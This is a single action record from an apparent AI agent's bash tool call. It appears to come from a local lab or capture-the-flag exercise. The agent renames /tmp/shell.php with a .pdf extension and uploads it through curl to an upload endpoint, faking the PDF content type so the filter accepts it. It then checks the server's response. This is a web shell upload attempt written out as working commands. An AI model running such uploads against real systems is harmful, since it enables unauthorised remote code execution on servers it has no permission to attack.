# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cp /tmp/shell.php /tmp/shell.php.pdf\ncurl -s -b 'PHPSESSID=jvadef3p461hbm1hnd2ovi20mj' -F 'invoice=@/tmp/shell.php.pdf;type=application/pdf' 'http://127.0.0.1:32827/upload.php' -o /tmp/up2.html -w '%{http_code}\\n'\ngrep -oiE 'upload[^\u003c]{0,120}' /tmp/up2.html | head -10","timeout":60},"identifier":"upload_pdf_ext"}
```

